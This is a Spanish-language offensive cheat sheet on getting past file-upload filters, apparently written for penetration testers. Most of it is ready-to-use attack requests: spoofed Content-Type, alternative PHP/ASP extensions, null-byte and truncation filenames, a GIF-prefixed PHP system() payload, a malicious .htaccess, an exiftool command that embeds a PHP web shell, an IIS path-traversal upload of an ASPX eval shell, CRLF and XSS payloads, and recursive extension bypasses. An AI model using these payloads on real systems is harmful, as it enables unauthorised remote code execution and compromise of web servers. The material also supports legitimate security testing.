# 🦕 ꧁𓊈File Upload𓊉꧂

> Técnicas comunes para evadir la seguridad al subir archivos con contenido malicioso.

## **`⃤⃞⃟⃤`** Content Type.
```php
POST /images/upload/ HTTP/1.1
Host: target.com
---------------------------829348923824    
Content-Disposition: form-data; name="uploaded"

Content-Type: application/octet-stream 
filename="test.asp"   ▶▶▶ eliminar el ; y bajarlo. solo si se ve asi 'Content-Type: application/octet-stream; filename="test.asp"'                                    
```

```php
POST /images/upload/ HTTP/1.1
Host: target.com
---
---------------------------829348923824
Content-Disposition: form-data; name="uploaded"; filename="archivo.php"
Content-Type: application/x-php ▶▶▶ image/png | image/jpeg | image/gif Lista completa ▼
```

https://www.iana.org/assignments/media-types/media-types.xhtml

## **`⃤⃞⃟⃤`** Extension por Defecto.
```php
POST /images/upload/ HTTP/1.1
Host: target.com
...
---------------------------829348923824
Content-Disposition: form-data; name="uploaded"; filename="test.php" ▶▶▶ test.php5 
Content-Type: application/x-php  Puede ser cualquier extensión que permita el servidor ▼
```

PHP

php3 | php4 | php5 | php7 | pht | phps | phar | phpt | pgif | phtml | phtm | inc

ASP

asp | aspx | config | cer | asa | aspx;1.jpg | soap

## **`⃤⃞⃟⃤`** Null Byte.
```php
POST /images/upload/ HTTP/1.1
Host: target.com
...
---------------------------829348923824
Content-Disposition: form-data; name="uploaded"; filename="test.php" ▶▶▶ test.%00.jpg
Content-Type: application/x-php                                       
```

Ejemplos

%00| %2500 | %252500 | 0x00 | \\x00| \\0 | \\u0000 | %c0%80 | %e0%80%80 | %f0%80%80%80 | %u0000 | %0a | %0d | %20 | %3a | %c0%80 | 0xff

## **`⃤⃞⃟⃤`** Magic Bytes.
```php
POST /images/upload/ HTTP/1.1
Host: target.com
...
---------------------------829348923824
Content-Disposition: form-data; name="uploaded"; filename="test.php"
Content-Type: image/gif

GIF89a; ▶▶▶ Primeros bytes de un archivo que identifican su formato real
<?php system("id") ?>                                   Lista completa ▼
```

https://en.wikipedia.org/wiki/List_of_file_signatures

## **`⃤⃞⃟⃤`** Apache .htaccess Parte 1.
```php
POST /images/upload/ HTTP/1.1
Host: target.com
...
---------------------------829348923824
Content-Disposition: form-data; name="uploaded"; filename=".htaccess" ▶▶▶ Archivo de configuración para servidores Apache que modifica su seguridad.
Content-Type: text/plain

AddType application/x-httpd-php .rce ▶▶▶ El nombre de la extensión ".rce" no importa puede ser cualquiera.
                                                             
```

## **`⃤⃞⃟⃤`** Apache .htaccess Parte 2.
```php
POST /images/upload/ HTTP/1.1
Host: target.com
...
---------------------------829348923824
Content-Disposition: form-data; name="uploaded"; filename="test.rce" ▶▶▶ Extensión nueva después de modificar el .htaccess
Content-Type: application/x-php
                                                             
```

## **`⃤⃞⃟⃤`** Exiftool.
```php
exiftool -Comment="<?php echo system('whoami'); ?>" imagen-valida.jpg -o img-final-modificada.php
```

## **`⃤⃞⃟⃤`** Path Traversal en IIS.
```php
POST /images/upload/ HTTP/1.1
Host: target.com
...
---------------------------829348923824
Content-Disposition: form-data; name="uploaded"; filename="cmd.aspx" 
Content-Type: application/octet-stream
<%@ Page Language="Jscript"%><%eval(Request.Item["cmd"],"unsafe");%> ▶▶▶ payload
---------------------------829348923824     
Content-Disposition: form-data; name="FilePath"
../cmd.aspx ▶▶▶ path traversal
---------------------------829348923824                                                 
```

## **`⃤⃞⃟⃤`** Extension Truncation.
```php
POST /images/upload/ HTTP/1.1
Host: target.com
...
---------------------------829348923824
Content-Disposition: form-data; name="uploaded"; filename="test.jsp#.dat" ▶▶▶ Truncamiento
Content-Type: image/pjpeg
test   ▶▶▶ testigo de texto plano                
---------------------------829348923824
Content-Disposition: form-data; name="test"
 ϴ                       
---------------------------829348923824                                                                                 
```

```php
POST /upload HTTP/1.1
Host: ejemplo.com
Content-Type: multipart/form-data; boundary=---------------------------7d83712
Content-Length: 350

-----------------------------7d83712
Content-Disposition: form-data; name="file_uploader"; filename="test.php;.jpg" ▶▶▶ Truncamiento
Content-Type: image/jpeg

-----------------------------7d83712--
```

Characters

test.php#/?&=+.jpg  
test.php;.jpg  
test.php/.jpg  
test.php#.jpg  
test.php.jpg  
test.php%00.jpg  
test.php%0d%0a.jpg  
&lt;test.php@.jpg&gt;  
test.php+.jpg  
test.php&.jpg  
test.php\`.jpg\\ >>despues de php va escape  
test.php?.jpg

## **`⃤⃞⃟⃤`** Parameter Tampering.
```php
POST /images/upload/algo?algo=ruta&algo HTTP/1.1 ▶▶▶ `error` pero `POST /images/upload/algo?algo=&algo` permitido
Host: target.com
...
---------------------------829348923824
Content-Disposition: form-data; name="uploaded"; filename="test.php" 
Content-Type: application/x-php
                                                             
```

## **`⃤⃞⃟⃤`** Control Character Injection.
```php
POST /images/upload/ HTTP/1.1
Host: target.com
...
---------------------------829348923824
Content-Disposition: form-data; name="uploaded"; filename0xff="test.asp" 
Content-Type: application/octet-stream                   ⬆ control character injection             
```

```php
POST /images/upload/ HTTP/1.1
Host: target.com
...
---------------------------829348923824
Content-Disposition: form-data; name="uploaded"; filename="test.0xffa0xffs0xffp" 
Content-Type: application/octet-stream                          ⬆ control character injection             
```

## **`⃤⃞⃟⃤`** Alternative Data Streams.
```php
POST /images/upload/ HTTP/1.1
Host: target.com
...
---------------------------829348923824
Content-Disposition: form-data; name="uploaded"; filename="test.php::$DATA" 
Content-Type: application/octet-stream                              ⬆ ADS windows         
```

## **`⃤⃞⃟⃤`** Content-Disposition.
```php
POST /images/upload/ HTTP/1.1
Host: target.com
...
---------------------------829348923824
Content-Disposition1: form-data; name="uploaded"; filename="test.asp"
                   ⬆ un simple numero
Content-Type: application/octet-stream                                       
```

https://en.wikipedia.org/wiki/Control_character

## **`⃤⃞⃟⃤`** Content-Type Boundary.
```php
POST /images/upload/ HTTP/1.1
Host: target.com
Content-Type: multipart/form-data; boundary =-------------------------829348923824
---------------------------829348923824    ⬆ un simple espacio
Content-Disposition: form-data; name="uploaded"; filename="test.asp"

Content-Type: application/octet-stream                                       
```

```php
POST /images/upload/ HTTP/1.1
Host: target.com
Content-Type: multipart/form-data; boundary =-------------------------829348923824test
---------------------------829348923824                                           ⬆ cualquier cosa
Content-Disposition: form-data; name="uploaded"; filename="test.asp"

Content-Type: application/octet-stream                                       
```

## **`⃤⃞⃟⃤`** CRLF Injection.
```php
POST /images/upload/ HTTP/1.1
Host: target.com
...
---------------------------829348923824
Content-Disposition: form-data; name="uploaded"; filename="test.php%0d%0a.jpg" ▶▶▶ CRLF 
Content-Type: application/x-php                                       
```

## **`⃤⃞⃟⃤`** XSS.
```php
POST /upload HTTP/1.1
Host: target.com
Content-Type: multipart/form-data; boundary=---------------------------12345

-----------------------------12345
Content-Disposition: form-data; name="avatar"; filename="test.jpg"
Content-Type: text/html

ÿøÿà<html>
<head><title>X</title></head>
<body>
    <script>alert('x');</script>
</body>
</html>
-----------------------------12345--
```

```php
POST /upload HTTP/1.1
Host: target.com
Content-Type: multipart/form-data; boundary=---------------------------12345

-----------------------------12345
Content-Disposition: form-data; name="avatar"; filename="<svg onload=confirm()>test.jpg"
Content-Type: image/jpg

ÿøÿà
-----------------------------12345--
```

## **`⃤⃞⃟⃤`** Recursive Filter Bypass.
```php
POST /images/upload/ HTTP/1.1
Host: target.com
...
---------------------------829348923824
Content-Disposition: form-data; name="uploaded"; filename="test.p.phphp"
Content-Type: application/x-php                                       
```

Mas ejemplos.

test.p.phphp  
test.ph.phpp  
test.pphphp  
test.phtmlhtml  
test.aspxaspx  
test.j.jspsp  
test.jsjspp  
test.jjsp  
test.jspxjspx  
test.p.p.phphphp

## **`⃤⃞⃟⃤`** Vulnerabilidades Comunes en Subida de Archivos.
```php
.svg: XXE, XSS, SSRF

.gif / .jpg / .png: XSS (Metadatos/Polyglots), RCE, LFI (vía procesamiento)

.csv / .xlsx: CSV Injection, SQLi (en nombres/celdas)

.xml: XXE, SSRF, DoS (Billion Laughs)

.avi / .mp4: LFI, SSRF, RCE (Explotación de FFmpeg)

.js: XSS, Open Redirect

.zip / .tar: RCE, Path Traversal (Zip Slip), DoS (Zip Bomb), LFI Gadget

.html / .htm / .shtml / .stm : XSS, Open Redirect, RCE

.pdf: XSS, SSRF, Local File Disclosure

.php / .asp / .jsp / .py / .sh: RCE directo 

.txt / .md: LFI, RFI, Path Traversal 

Cualquier Extensión: SQLi, Path Traversal, Command Injection (Inyección en el nombre del archivo)
```
